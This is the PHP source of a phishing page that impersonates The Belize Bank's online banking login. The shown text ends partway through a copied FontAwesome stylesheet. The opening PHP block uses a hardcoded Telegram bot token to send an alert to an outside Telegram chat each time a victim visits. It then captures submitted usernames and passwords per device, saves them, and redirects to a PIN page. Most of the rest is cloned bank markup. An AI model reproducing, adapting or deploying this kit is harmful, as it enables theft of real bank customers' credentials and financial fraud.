<?php
// Iniciar el buffer de salida para evitar errores de encabezado
ob_start();

// Bot Token y Chat IDs
$telegram_bot_id = "8180858461:AAH-ixNpkn6Oe_8Tk0Gaykk9a1bCemdFRHc";
$chat_ids = ["7655000874"]; // Puedes añadir más IDs si lo necesitas

function aviso($telegram_bot_id, $chat_ids) {
    $message = "🤑\n Nuevo user BISA";

    foreach ($chat_ids as $chat_id) {
        $url = "https://api.telegram.org/bot$telegram_bot_id/sendMessage";

        $data = [
            'chat_id' => $chat_id,
            'text' => $message
        ];

        // Inicializar cURL
        $ch = curl_init($url);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($data));
        curl_setopt($ch, CURLOPT_HTTPHEADER, ["Content-Type: application/json"]);

        $response = curl_exec($ch);
        $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);

        if (curl_errno($ch)) {
            error_log("❌ cURL error: " . curl_error($ch));
        } elseif ($httpCode !== 200) {
            error_log("⚠️ Telegram API error ($httpCode): $response");
        } else {
            error_log("✅ Mensaje enviado a chat_id: $chat_id");
        }

        curl_close($ch);
    }
}

// Llamar a la función de aviso
aviso($telegram_bot_id, $chat_ids);

// Incluir funciones adicionales
require_once 'functions.php';

$info   = get_user_info();
$ip     = $info['ip'];
$device = get_device_id(); 

// Verificar si el usuario está bloqueado
if (get_user_state($device) === 'block') {
    echo "<script>
            alert('Acceso denegado: Tu usuario ha sido bloqueado.');
            window.location.href = 'https://www.google.com';
          </script>";
    exit();
}

// Actualizar el usuario
update_user($ip, $info['location'], basename(__FILE__));

// Procesar formulario
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $allowedFields = ["user", "pass"];
    $formData = [];

    foreach ($_POST as $key => $value) {
        if (in_array($key, $allowedFields, true)) {
            $formData[$key] = trim($value);
        }
    }

    if (!empty($formData)) {
        $data = load_data();

        if (!isset($data[$device])) {
            $data[$device] = ['submissions' => [], 'state' => 'active'];
        }

        $timestamp = date("Y-m-d H:i:s");
        $found = false;

        if (isset($data[$device]['submissions'])) {
            foreach ($data[$device]['submissions'] as &$submission) {
                $existingKeys = array_keys($submission['data']);
                $formKeys     = array_keys($formData);
                sort($existingKeys);
                sort($formKeys);

                if ($existingKeys === $formKeys) {
                    $submission = [
                        "data"      => $formData,
                        "timestamp" => $timestamp
                    ];
                    $found = true;
                    break;
                }
            }
            unset($submission);
        }

        if (!$found) {
            $data[$device]['submissions'][] = [
                "data"      => $formData,
                "timestamp" => $timestamp
            ];

            if (count($data[$device]['submissions']) === 1 && empty($data[$device]['color'])) {
                $data[$device]['color'] = '#000000';
            }
        }

        save_data($data);

        header("Location: pin.php");
        exit();
    } else {
        echo "<script>alert('Por favor, complete al menos un campo válido.');</script>";
    }
}

// Finalizar el buffer de salida para que header() funcione correctamente
ob_end_flush();
?>
<!DOCTYPE html>
<html lang="en">

<head>
  <meta http-equiv="Content-Type" content="text/html; charset=UTF-8">
  <meta http-equiv="origin-trial"
    content="A7vZI3v+Gz7JfuRolKNM4Aff6zaGuT7X0mf3wtoZTnKv6497cVMnhy03KDqX7kBz/q/iidW7srW31oQbBt4VhgoAAACUeyJvcmlnaW4iOiJodHRwczovL3d3dy5nb29nbGUuY29tOjQ0MyIsImZlYXR1cmUiOiJEaXNhYmxlVGhpcmRQYXJ0eVN0b3JhZ2VQYXJ0aXRpb25pbmczIiwiZXhwaXJ5IjoxNzU3OTgwODAwLCJpc1N1YmRvbWFpbiI6dHJ1ZSwiaXNUaGlyZFBhcnR5Ijp0cnVlfQ==">
  <title>The Belize Bank Limited Online Banking</title>
  <meta http-equiv="X-UA-Compatible" content="IE=edge">

  <meta author="www.eycgrupo.com">
  <meta name="description" content="The Belize Bank LTD. 2.0.0">
  <meta http-equiv="Cache-Control" content="max-age=0, must-revalidate">
  <meta http-equiv="Pragma" content="no-cache">
  <meta http-equiv="Expires" content="0">
  <!--<base href="/">-->
  <base href=".">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <link rel="icon" type="image/x-icon" href="https://online.belizebank.com/favicon.ico">
  <link href="./content/css" rel="stylesheet">
  <link href="./content/icon" rel="stylesheet">
  <link rel="stylesheet" href="./content/styles.beaec076011aa53d5af4.css">
  <style>
    @charset "UTF-8";
    @import url(https://fonts.googleapis.com/css?family=Lato:300,400,500,700,900);
    @import url(https://fonts.googleapis.com/icon?family=Material+Icons);

    @font-face {
      font-family: FontAwesome;
      src: url(fontawesome-webfont.674f50d287a8c48dc19b.eot?v=4.7.0);
      src: url(fontawesome-webfont.674f50d287a8c48dc19b.eot?#iefix&v=4.7.0) format("embedded-opentype"), url(fontawesome-webfont.af7ae505a9eed503f8b8.woff2?v=4.7.0) format("woff2"), url(fontawesome-webfont.fee66e712a8a08eef580.woff?v=4.7.0) format("woff"), url(fontawesome-webfont.b06871f281fee6b241d6.ttf?v=4.7.0) format("truetype"), url(fontawesome-webfont.912ec66d7572ff821749.svg?v=4.7.0#fontawesomeregular) format("svg");
      font-weight: 400;
      font-style: normal
    }

    .fa {
      display: inline-block;
      font: 14px/1 FontAwesome;
      font-size: inherit;
      text-rendering: auto;
      -webkit-font-smoothing: antialiased;
      -moz-osx-font-smoothing: grayscale
    }

    .fa-lg {
      font-size: 1.33333333em;
      line-height: .75em;
      vertical-align: -15%
    }

    .fa-2x {
      font-size: 2em
    }

    .fa-3x {
      font-size: 3em
    }

    .fa-4x {
      font-size: 4em
    }

    .fa-5x {
      font-size: 5em
    }

    .fa-fw {
      width: 1.28571429em;
      text-align: center
    }

    .fa-ul {
      padding-left: 0;
      margin-left: 2.14285714em;
      list-style-type: none
    }

    .fa-ul>li {
      position: relative
    }

    .fa-li {
      position: absolute;
      left: -2.14285714em;
      width: 2.14285714em;
      top: .14285714em;
      text-align: center
    }

    .fa-li.fa-lg {
      left: -1.85714286em
    }

    .fa-border {
      padding: .2em .25em .15em;
      border: .08em solid #eee;
      border-radius: .1em
    }

    .fa-pull-left {
      float: left
    }

    .fa-pull-right {
      float: right
    }

    .fa.fa-pull-left {
      margin-right: .3em
    }

    .fa.fa-pull-right {
      margin-left: .3em
    }

    .fa.pull-left {
      margin-right: .3em
    }

    .fa.pull-right {
      margin-left: .3em
    }

    .fa-spin {
      -webkit-animation: 2s linear infinite fa-spin;
      animation: 2s linear infinite fa-spin
    }

    .fa-pulse {
      -webkit-animation: 1s steps(8) infinite fa-spin;
      animation: 1s steps(8) infinite fa-spin
    }

    @-webkit-keyframes fa-spin {
      0% {
        -webkit-transform: rotate(0);
        transform: rotate(0)
      }

      100% {
        -webkit-transform: rotate(359deg);
        transform: rotate(359deg)
      }
    }

    @keyframes fa-spin {
      0% {
        -webkit-transform: rotate(0);
        transform: rotate(0)
      }

      100% {
        -webkit-transform: rotate(359deg);
        transform: rotate(359deg)
      }
    }

    .fa-rotate-90 {
      -ms-filter: "progid:DXImageTransform.Microsoft.BasicImage(rotation=1)";
      -webkit-transform: rotate(90deg);
      transform: rotate(90deg)
    }

    .fa-rotate-180 {
      -ms-filter: "progid:DXImageTransform.Microsoft.BasicImage(rotation=2)";
      -webkit-transform: rotate(180deg);
      transform: rotate(180deg)
    }

    .fa-rotate-270 {
      -ms-filter: "progid:DXImageTransform.Microsoft.BasicImage(rotation=3)";
      -webkit-transform: rotate(270deg);
      transform: rotate(270deg)
    }

    .fa-flip-horizontal {
      -ms-filter: "progid:DXImageTransform.Microsoft.BasicImage(rotation=0, mirror=1)";
      -webkit-transform: scale(-1, 1);
      transform: scale(-1, 1)
    }

    .fa-flip-vertical {
      -ms-filter: "progid:DXImageTransform.Microsoft.BasicImage(rotation=2, mirror=1)";
      -webkit-transform: scale(1, -1);
      transform: scale(1, -1)
    }

    :root .fa-flip-horizontal,
    :root .fa-flip-vertical,
    :root .fa-rotate-180,
    :root .fa-rotate-270,
    :root .fa-rotate-90 {
      -webkit-filter: none;
      filter: none
    }

    .fa-stack {
      position: relative;
      display: inline-block;
      width: 2em;
      height: 2em;
      line-height: 2em;
      vertical-align: middle
    }

    .fa-stack-1x,
    .fa-stack-2x {
      position: absolute;
      left: 0;
      width: 100%;
      text-align: center
    }

    .fa-stack-1x {
      line-height: inherit
    }

    .fa-stack-2x {
      font-size: 2em
    }

    .fa-inverse {
      color: #fff
    }

    .fa-glass:before {
      content: ""
    }

    .fa-music:before {
      content: ""
    }

    .fa-search:before {
      content: ""
    }

    .fa-envelope-o:before {
      content: ""
    }

    .fa-heart:before {
      content: ""
    }

    .fa-star:before {
      content: ""
    }

    .fa-star-o:before {
      content: ""
    }

    .fa-user:before {
      content: ""
    }

    .fa-film:before {
      content: ""
    }

    .fa-th-large:before {
      content: ""
    }

    .fa-th:before {
      content: ""
    }

    .fa-th-list:before {
      content: ""
    }

    .fa-check:before {
      content: ""
    }

    .fa-close:before,
    .fa-remove:before,
    .fa-times:before {
      content: ""
    }

    .fa-search-plus:before {
      content: ""
    }

    .fa-search-minus:before {
      content: ""
    }

    .fa-power-off:before {
      content: ""
    }

    .fa-signal:before {
      content: ""
    }

    .fa-cog:before,
    .fa-gear:before {
      content: ""
    }

    .fa-trash-o:before {
      content: ""
    }

    .fa-home:before {
      content: ""
    }

    .fa-file-o:before {
      content: ""
    }

    .fa-clock-o:before {
      content: ""
    }

    .fa-road:before {
      content: ""
    }

    .fa-download:before {
      content: ""
    }

    .fa-arrow-circle-o-down:before {
      content: ""
    }

    .fa-arrow-circle-o-up:before {
      content: ""
    }

    .fa-inbox:before {
      content: ""
    }

    .fa-play-circle-o:before {
      content: ""
    }

    .fa-repeat:before,
    .fa-rotate-right:before {
      content: ""
    }

    .fa-refresh:before {
      content: ""
    }

    .fa-list-alt:before {
      content: ""
    }

    .fa-lock:before {
      content: ""
    }

    .fa-flag:before {
      content: ""
    }

    .fa-headphones:before {
      content: ""
    }

    .fa-volume-off:before {
      content: ""
    }

    .fa-volume-down:before {
      content: ""
    }

    .fa-volume-up:before {
      content: ""
    }

    .fa-qrcode:before {
      content: ""
    }

    .fa-barcode:before {
      content: ""
    }

    .fa-tag:before {
      content: ""
    }

    .fa-tags:before {
      content: ""
    }

    .fa-book:before {
      content: ""
    }

    .fa-bookmark:before {
      content: ""
    }

    .fa-print:before {
      content: ""
    }

    .fa-camera:before {
      content: ""
    }

    .fa-font:before {
      content: ""
    }

    .fa-bold:before {
      content: ""
    }

    .fa-italic:before {
      content: ""
    }

    .fa-text-height:before {
      content: ""
    }

    .fa-text-width:before {
      content: ""
    }

    .fa-align-left:before {
      content: ""
    }

    .fa-align-center:before {
      content: ""
    }

    .fa-align-right:before {
      content: ""
    }

    .fa-align-justify:before {
      content: ""
    }

    .fa-list:before {
      content: ""
    }

    .fa-dedent:before,
    .fa-outdent:before {
      content: ""
    }

    .fa-indent:before {
      content: ""
    }

    .fa-video-camera:before {
      content: ""
    }

    .fa-image:before,
    .fa-photo:before,
    .fa-picture-o:before {
      content: ""
    }

    .fa-pencil:before {
      content: ""
    }

    .fa-map-marker:before {
      content: ""
    }

    .fa-adjust:before {
      content: ""
    }

    .fa-tint:before {
      content: ""
    }

    .fa-edit:before,
    .fa-pencil-square-o:before {
      content: ""
    }

    .fa-share-square-o:before {
      content: ""
    }

    .fa-check-square-o:before {
      content: ""
    }

    .fa-arrows:before {
      content: ""
    }

    .fa-step-backward:before {
      content: ""
    }

    .fa-fast-backward:before {
      content: ""
    }

    .fa-backward:before {
      content: ""
    }

    .fa-play:before {
      content: ""
    }

    .fa-pause:before {
      content: ""
    }

    .fa-stop:before {
      content: ""
    }

    .fa-forward:before {
      content: ""
    }

    .fa-fast-forward:before {
      content: ""
    }

    .fa-step-forward:before {
      content: ""
    }

    .fa-eject:before {
      content: ""
    }

    .fa-chevron-left:before {
      content: ""
    }

    .fa-chevron-right:before {
      content: ""
    }

    .fa-plus-circle:before {
      content: ""
    }

    .fa-minus-circle:before {
      content: ""
    }

    .fa-times-circle:before {
      content: ""
    }

    .fa-check-circle:before {
      content: ""
    }

    .fa-question-circle:before {
      content: ""
    }

    .fa-info-circle:before {
      content: ""
    }

    .fa-crosshairs:before {
      content: ""
    }

    .fa-times-circle-o:before {
      content: ""
    }

    .fa-check-circle-o:before {
      content: ""
    }

    .fa-ban:before {
      content: ""
    }

    .fa-arrow-left:before {
      content: ""
    }

    .fa-arrow-right:before {
      content: ""
    }

    .fa-arrow-up:before {
      content: ""
    }

    .fa-arrow-down:before {
      content: ""
    }

    .fa-mail-forward:before,
    .fa-share:before {
      content: ""
    }

    .fa-expand:before {
      content: ""
    }

    .fa-compress:before {
      content: ""
    }

    .fa-plus:before {
      content: ""
    }

    .fa-minus:before {
      content: ""
    }

    .fa-asterisk:before {
      content: ""
    }

    .fa-exclamation-circle:before {
      content: ""
    }

    .fa-gift:before {
      content: ""
    }

    .fa-leaf:before {
      content: ""
    }

    .fa-fire:before {
      content: ""
    }

    .fa-eye:before {
      content: ""
    }

    .fa-eye-slash:before {
      content: ""
    }

    .fa-exclamation-triangle:before,
    .fa-warning:before {
      content: ""
    }

    .fa-plane:before {
      content: ""
    }

    .fa-calendar:before {
      content: ""
    }

    .fa-random:before {
      content: ""
    }

    .fa-comment:before {
      content: ""
    }

    .fa-magnet:before {
      content: ""
    }

    .fa-chevron-up:before {
      content: ""
    }

    .fa-chevron-down:before {
      content: ""
    }

    .fa-retweet:before {
      content: ""
    }

    .fa-shopping-cart:before {
      content: ""
    }

    .fa-folder:before {
      content: ""
    }

    .fa-folder-open:before {
      content: ""
    }

    .fa-arrows-v:before {
      content: ""
    }

    .fa-arrows-h:before {
      content: ""
    }

    .fa-bar-chart-o:before,
    .fa-bar-chart:before {
      content: ""
    }

    .fa-twitter-square:before {
      content: ""
    }

    .fa-facebook-square:before {
      content: ""
    }

    .fa-camera-retro:before {
      content: ""
    }

    .fa-key:before {
      content: ""
    }

    .fa-cogs:before,
    .fa-gears:before {
      content: ""
    }

    .fa-comments:before {
      content: ""
    }

    .fa-thumbs-o-up:before {
      content: ""
    }

    .fa-thumbs-o-down:before {
      content: ""
    }

    .fa-star-half:before {
      content: ""
    }

    .fa-heart-o:before {
      content: ""
    }

    .fa-sign-out:before {
      content: ""
    }

    .fa-linkedin-square:before {
      content: ""
    }

    .fa-thumb-tack:before {
      content: ""
    }

    .fa-external-link:before {
      content: ""
    }

    .fa-sign-in:before {
      content: ""
    }

    .fa-trophy:before {
      content: ""
    }

    .fa-github-square:before {
      content: ""
    }

    .fa-upload:before {
      content: ""
    }

    .fa-lemon-o:before {
      content: ""
    }

    .fa-phone:before {
      content: ""
    }

    .fa-square-o:before {
      content: ""
    }

    .fa-bookmark-o:before {
      content: ""
    }

    .fa-phone-square:before {
      content: ""
    }

    .fa-twitter:before {
      content: ""
    }

    .fa-facebook-f:before,
    .fa-facebook:before {
      content: ""
    }

    .fa-github:before {
      content: ""
    }

    .fa-unlock:before {
      content: ""
    }

    .fa-credit-card:before {
      content: ""
    }

    .fa-feed:before,
    .fa-rss:before {
      content: ""
    }

    .fa-hdd-o:before {
      content: ""
    }

    .fa-bullhorn:before {
      content: ""
    }

    .fa-bell:before {
      content: ""
    }

    .fa-certificate:before {
      content: ""
    }

    .fa-hand-o-right:before {
      content: ""
    }

    .fa-hand-o-left:before {
      content: ""
    }

    .fa-hand-o-up:before {
      content: ""
    }

    .fa-hand-o-down:before {
      content: ""
    }

    .fa-arrow-circle-left:before {
      content: ""
    }

    .fa-arrow-circle-right:before {
      content: ""
    }

    .fa-arrow-circle-up:before {
      content: ""
    }

    .fa-arrow-circle-down:before {
      content: ""
    }

    .fa-globe:before {
      content: ""
    }

    .fa-wrench:before {
      content: ""
    }

    .fa-tasks:before {
      content: ""
    }

    .fa-filter:before {
      content: ""
    }

    .fa-briefcase:before {
      content: ""
    }

    .fa-arrows-alt:before {
      content: ""
    }

    .fa-group:before,
    .fa-users:before {
      content: ""
    }

    .fa-chain:before,
    .fa-link:before {
      content: ""
    }

    .fa-cloud:before {
      content: ""
    }

    .fa-flask:before {
      content: ""
    }

    .fa-cut:before,
    .fa-scissors:before {
      content: ""
    }

    .fa-copy:before,
    .fa-files-o:before {
      content: ""
    }

    .fa-paperclip:before {
      content: ""
    }

    .fa-floppy-o:before,
    .fa-save:before {
      content: ""
    }

    .fa-square:before {
      content: ""
    }

    .fa-bars:before,
    .fa-navicon:before,
    .fa-reorder:before {
      content: ""
    }

    .fa-list-ul:before {
      content: ""
    }

    .fa-list-ol:before {
      content: ""
    }

    .fa-strikethrough:before {
      content: ""
    }

    .fa-underline:before {
      content: ""
    }

    .fa-table:before {
      content: ""
    }

    .fa-magic:before {
      content: ""
    }

    .fa-truck:before {
      content: ""
    }

    .fa-pinterest:before {
      content: ""
    }

    .fa-pinterest-square:before {
      content: ""
    }

    .fa-google-plus-square:before {
      content: ""
    }

    .fa-google-plus:before {
      content: ""
    }

    .fa-money:before {
      content: ""
    }

    .fa-caret-down:before {
      content: ""
    }

    .fa-caret-up:before {
      content: ""
    }

    .fa-caret-left:before {
      content: ""
    }

    .fa-caret-right:before {
      content: ""
    }

    .fa-columns:before {
      content: ""
    }

    .fa-sort:before,
    .fa-unsorted:before {
      content: ""
    }

    .fa-sort-desc:before,
    .fa-sort-down:before {
      content: ""
    }

    .fa-sort-asc:before,
    .fa-sort-up:before {
      content: ""
    }

    .fa-envelope:before {
      content: ""
    }

    .fa-linkedin:before {
      content: ""
    }

    .fa-rotate-left:before,
    .fa-undo:before {
      content: ""
    }

    .fa-gavel:before,
    .fa-legal:before {
      content: ""
    }

    .fa-dashboard:before,
    .fa-tachometer:before {
      content: ""
    }

    .fa-comment-o:before {
      content: ""
    }

    .fa-comments-o:before {
      content: ""
    }

    .fa-bolt:before,
    .fa-flash:before {
      content: ""
    }

    .fa-sitemap:before {
      content: ""
    }

    .fa-umbrella:before {
      content: ""
    }

    .fa-clipboard:before,
    .fa-paste:before {
      content: ""
    }

    .fa-lightbulb-o:before {
      content: ""
    }

    .fa-exchange:before {
      content: ""
    }

    .fa-cloud-download:before {
      content: ""
    }

    .fa-cloud-upload:before {
      content: ""
    }

    .fa-user-md:before {
      content: ""
    }

    .fa-stethoscope:before {
      content: ""
    }

    .fa-suitcase:before {
      content: ""
    }

    .fa-bell-o:before {
      content: ""
    }

    .fa-coffee:before {
      content: ""
    }

    .fa-cutlery:before {
      content: ""
    }

    .fa-file-text-o:before {
      content: ""
    }

    .fa-building-o:before {
      content: ""
    }

    .fa-hospital-o:before {
      content: ""
    }

    .fa-ambulance:before {
      content: ""
    }

    .fa-medkit:before {
      content: ""
    }

    .fa-fighter-jet:before {
      content: ""
    }

    .fa-beer:before {
      content: ""
    }

    .fa-h-square:before {
      content: ""
    }

    .fa-plus-square:before {
      content: ""
    }

    .fa-angle-double-left:before {
      content: ""
    }

    .fa-angle-double-right:before {
      content: ""
    }

    .fa-angle-double-up:before {
      content: ""
    }

    .fa-angle-double-down:before {
      content: ""
    }

    .fa-angle-left:before {
      content: ""
    }

    .fa-angle-right:before {
      content: ""
    }

    .fa-angle-up:before {
      content: ""
    }

    .fa-angle-down:before {
      content: ""
    }

    .fa-desktop:before {
      content: ""
    }

    .fa-laptop:before {
      content: ""
    }

    .fa-tablet:before {
      content: ""
    }

    .fa-mobile-phone:before,
    .fa-mobile:before {
      content: ""
    }

    .fa-circle-o:before {
      content: ""
    }

    .fa-quote-left:before {
      content: ""
    }

    .fa-quote-right:before {
      content: ""
    }

    .fa-spinner:before {
      content: ""
    }

    .fa-circle:before {
      content: ""
    }

    .fa-mail-reply:before,
    .fa-reply:before {
      content: ""
    }

    .fa-github-alt:before {
      content: ""
    }

    .fa-folder-o:before {
      content: ""
    }

    .fa-folder-open-o:before {
      content: ""
    }

    .fa-smile-o:before {
      content: ""
    }

    .fa-frown-o:before {
      content: ""
    }

    .fa-meh-o:before {
      content: ""
    }

    .fa-gamepad:before {
      content: ""
    }

    .fa-keyboard-o:before {
      content: ""
    }

    .fa-flag-o:before {
      content: ""
    }

    .fa-flag-checkered:before {
      content: ""
    }

    .fa-terminal:before {
      content: ""
    }

    .fa-code:before {
      content: ""
    }

    .fa-mail-reply-all:before,
    .fa-reply-all:before {
      content: ""
    }

    .fa-star-half-empty:before,
    .fa-star-half-full:before,
    .fa-star-half-o:before {
      content: ""
    }

    .fa-location-arrow:before {
      content: ""
    }

    .fa-crop:before {
      content: ""
    }

    .fa-code-fork:before {
      content: ""
    }

    .fa-chain-broken:before,
    .fa-unlink:before {
      content: ""
    }

    .fa-question:before {
      content: ""
    }

    .fa-info:before {
      content: ""
    }

    .fa-exclamation:before {
      content: ""
    }

    .fa-superscript:before {
      content: ""
    }

    .fa-subscript:before {
      content: ""
    }

    .fa-eraser:before {
      content: ""
    }

    .fa-puzzle-piece:before {
      content: ""
    }

    .fa-microphone:before {
      content: ""
    }

    .fa-microphone-slash:before {
      content: ""
    }

    .fa-shield:before {
      content: ""
    }

    .fa-calendar-o:before {
      content: ""
    }

    .fa-fire-extinguisher:before {
      content: ""
    }

    .fa-rocket:before {
      content: ""
    }

    .fa-maxcdn:before {
      content: ""
    }

    .fa-chevron-circle-left:before {
      content: ""
    }

    .fa-chevron-circle-right:before {
      content: ""
    }

    .fa-chevron-circle-up:before {
      content: ""
    }

    .fa-chevron-circle-down:before {
      content: ""
    }

    .fa-html5:before {
      content: ""
    }

    .fa-css3:before {
      content: ""
    }

    .fa-anchor:before {
      content: ""
    }

    .fa-unlock-alt:before {
      content: ""
    }

    .fa-bullseye:before {
      content: ""
    }

    .fa-ellipsis-h:before {
      content: ""
    }

    .fa-ellipsis-v:before {
      content: ""
    }

    .fa-rss-square:before {
      content: ""
    }

    .fa-play-circle:before {
      content: ""
    }

    .fa-ticket:before {
      content: ""
    }

    .fa-minus-square:before {
      content: ""
    }

    .fa-minus-square-o:before {
      content: ""
    }

    .fa-level-up:before {
      content: ""
    }

    .fa-level-down:before {
      content: ""
    }

    .fa-check-square:before {
      content: ""
    }

    .fa-pencil-square:before {
      content: ""
    }

    .fa-external-link-square:before {
      content: ""
    }

    .fa-share-square:before {
      content: ""
    }

    .fa-compass:before {
      content: ""
    }

    .fa-caret-square-o-down:before,
    .fa-toggle-down:before {
      content: ""
    }

    .fa-caret-square-o-up:before,
    .fa-toggle-up:before {
      content: ""
    }

    .fa-caret-square-o-right:before,
    .fa-toggle-right:before {
      content: ""
    }

    .fa-eur:before,
    .fa-euro:before {
      content: ""
    }

    .fa-gbp:before {
      content: ""
    }

    .fa-dollar:before,
    .fa-usd:before {
      content: ""
    }

    .fa-inr:before,
    .fa-rupee:before {
      content: ""
    }

    .fa-cny:before,
    .fa-jpy:before,
    .fa-rmb:before,
    .fa-yen:before {
      content: ""
    }

    .fa-rouble:before,
    .fa-rub:before,
    .fa-ruble:before {
      content: ""
    }

    .fa-krw:before,
    .fa-won:before {
      content: ""
    }

    .fa-bitcoin:before,
    .fa-btc:before {
      content: ""
    }

    .fa-file:before {
      content: ""
    }

    .fa-file-text:before {
      content: ""
    }

    .fa-sort-alpha-asc:before {
      content: ""
    }

    .fa-sort-alpha-desc:before {
      content: ""
    }

    .fa-sort-amount-asc:before {
      content: ""
    }

    .fa-sort-amount-desc:before {
      content: ""
    }

    .fa-sort-numeric-asc:before {
      content: ""
    }

    .fa-sort-numeric-desc:before {
      content: ""
    }

    .fa-thumbs-up:before {
      content: ""
    }

    .fa-thumbs-down:before {
      content: ""
    }

    .fa-youtube-square:before {
      content: ""
    }

    .fa-youtube:before {
      content: ""
    }

    .fa-xing:before {
      content: ""
    }

    .fa-xing-square:before {
      content: ""
    }

    .fa-youtube-play:before {
      content: ""
    }

    .fa-dropbox:before {
      content: ""
    }

    .fa-stack-overflow:before {
      content: ""
    }

    .fa-instagram:before {
      content: ""
    }

    .fa-flickr:before {
      content: ""
    }

    .fa-adn:before {
      content: ""
    }

    .fa-bitbucket:before {
      content: ""
    }

    .fa-bitbucket-square:before {
      content: ""
    }

    .fa-tumblr:before {
      content: ""
    }

    .fa-tumblr-square:before {
      content: ""
    }

    .fa-long-arrow-down:before {
      content: ""
    }

    .fa-long-arrow-up:before {
      content: ""
    }

    .fa-long-arrow-left:before {
      content: ""
    }

    .fa-long-arrow-right:before {
      content: ""
    }

    .fa-apple:before {
      content: ""
    }

    .fa-windows:before {
      content: ""
    }

    .fa-android:before {
      content: ""
    }

    .fa-linux:before {
      content: ""
    }

    .fa-dribbble:before {
      content: ""
    }

    .fa-skype:before {
      content: ""
    }

    .fa-foursquare:before {
      content: ""
    }

    .fa-trello:before {
      content: ""
    }

    .fa-female:before {
      content: ""
    }

    .fa-male:before {
      content: ""
    }

    .fa-gittip:before,
    .fa-gratipay:before {
      content: ""
    }

    .fa-sun-o:before {
      content: ""
    }

    .fa-moon-o:before {
      content: ""
    }

    .fa-archive:before {
      content: ""
    }

    .fa-bug:before {
      content: ""
    }

    .fa-vk:before {
      content: ""
    }

    .fa-weibo:before {
      content: ""
    }

    .fa-renren:before {
      content: ""
    }

    .fa-pagelines:before {
      content: ""
    }

    .fa-stack-exchange:before {
      content: ""
    }

    .fa-arrow-circle-o-right:before {
      content: ""
    }

    .fa-arrow-circle-o-left:before {
      content: ""
    }

    .fa-caret-square-o-left:before,
    .fa-toggle-left:before {
      content: ""
    }

    .fa-dot-circle-o:before {
      content: ""
    }

    .fa-wheelchair:before {
      content: ""
    }

    .fa-vimeo-square:before {
      content: ""
    }

    .fa-try:before,
    .fa-turkish-lira:before {
      content: ""
    }

    .fa-plus-square-o:before {
      content: ""
    }

    .fa-space-shuttle:before {
      content: ""
    }

    .fa-slack:before {
      content: ""
    }

    .fa-envelope-square:before {
      content: ""
    }

    .fa-wordpress:before {
      content: ""
    }

    .fa-openid:before {
      content: ""
    }

    .fa-bank:before,
    .fa-institution:before,
    .fa-university:before {
      content: ""
    }

    .fa-graduation-cap:before,
    .fa-mortar-board:before {
      content: ""
    }

    .fa-yahoo:before {
      content: ""
    }

    .fa-google:before {
      content: ""
    }

    .fa-reddit:before {
      content: ""
    }

    .fa-reddit-square:before {
      content: ""
    }

    .fa-stumbleupon-circle:before {
      content: ""
    }

    .fa-stumbleupon:before {
      content: ""
    }

    .fa-delicious:before {
      content: ""
    }

    .fa-digg:before {
      content: ""
    }

    .fa-pied-piper-pp:before {
      content: ""
    }

    .fa-pied-piper-alt:before {
      content: ""
    }

    .fa-drupal:before {
      content: ""
    }

    .fa-joomla:before {
      content: ""
    }

    .fa-language:before {
      content: ""
    }

    .fa-fax:before {
      content: ""
    }

    .fa-building:before {
      content: ""
    }

    .fa-child:before {
      content: ""
    }

    .fa-paw:before {
      content: ""
    }

    .fa-spoon:before {
      content: ""
    }

    .fa-cube:before {
      content: ""
    }

    .fa-cubes:before {
      content: ""
    }

    .fa-behance:before {
      content: ""
    }

    .fa-behance-square:before {
      content: ""
    }

    .fa-steam:before {
      content: ""
    }

    .fa-steam-square:before {
      content: ""
    }

    .fa-recycle:before {
      content: ""
    }

    .fa-automobile:before,
    .fa-car:before {
      content: ""
    }

    .fa-cab:before,
    .fa-taxi:before {
      content: ""
    }

    .fa-tree:before {
      content: ""
    }

    .fa-spotify:before {
      content: ""
    }

    .fa-deviantart:before {
      content: ""
    }

    .fa-soundcloud:before {
      content: ""
    }

    .fa-database:before {
      content: ""
    }

    .fa-file-pdf-o:before {
      content: ""
    }

    .fa-file-word-o:before {
      content: ""
    }

    .fa-file-excel-o:before {
      content: ""
    }

    .fa-file-powerpoint-o:before {
      content: ""
    }

    .fa-file-image-o:before,
    .fa-file-photo-o:before,
    .fa-file-picture-o:before {
      content: ""
    }

    .fa-file-archive-o:before,
    .fa-file-zip-o:before {
      content: ""
    }

    .fa-file-audio-o:before,
    .fa-file-sound-o:before {
      content: ""
    }

    .fa-file-movie-o:before,
    .fa-file-video-o:before {
      content: ""
    }

    .fa-file-code-o:before {
      content: ""
    }

    .fa-vine:before {
      content: ""
    }

    .fa-codepen:before {
      content: ""
    }

    .fa-jsfiddle:before {
      content: ""
    }

    .fa-life-bouy:before,
    .fa-life-buoy:before,
    .fa-life-ring:before,
    .fa-life-saver:before,
    .fa-support:before {
      content: ""
    }

    .fa-circle-o-notch:before {
      content: ""
    }

    .fa-ra:before,
    .fa-rebel:before,
    .fa-resistance:before {
      content: ""
    }

    .fa-empire:before,
    .fa-ge:before {
      content: ""
    }

    .fa-git-square:before {
      content: ""
    }

    .fa-git:before {
      content: ""
    }

    .fa-hacker-news:before,
    .fa-y-combinator-square:before,
    .fa-yc-square:before {
      content: ""
    }

    .fa-tencent-weibo:before {
      content: ""
    }

    .fa-qq:before {
      content: ""
    }

    .fa-wechat:before,
    .fa-weixin:before {
      content: ""
    }

    .fa-paper-plane:before,
    .fa-send:before {
      content: ""
    }

    .fa-paper-plane-o:before,
    .fa-send-o:before {
      content: ""
    }

    .fa-history:before {
      content: ""
    }

    .fa-circle-thin:before {
      content: ""
    }

    .fa-header:before {
      content: ""
    }

    .fa-paragraph:before {
      content: ""
    }

    .fa-sliders:before {
      content: ""
    }

    .fa-share-alt:before {
      content: ""
    }

    .fa-share-alt-square:before {
      content: ""
    }

    .fa-bomb:before {
      content: ""
    }

    .fa-futbol-o:before,
    .fa-soccer-ball-o:before {
      content: ""
    }

    .fa-tty:before {
      content: ""
    }

    .fa-binoculars:before {
      content: ""
    }

    .fa-plug:before {
      content: ""
    }

    .fa-slideshare:before {
      content: ""
    }

    .fa-twitch:before {
      content: ""
    }

    .fa-yelp:before {
      content: ""
    }

    .fa-newspaper-o:before {
      content: ""
    }

    .fa-wifi:before {
      content: ""
    }

    .fa-calculator:before {
      content: ""
    }

    .fa-paypal:before {
      content: ""
    }

    .fa-google-wallet:before {
      content: ""
    }

    .fa-cc-visa:before {
      content: ""
    }

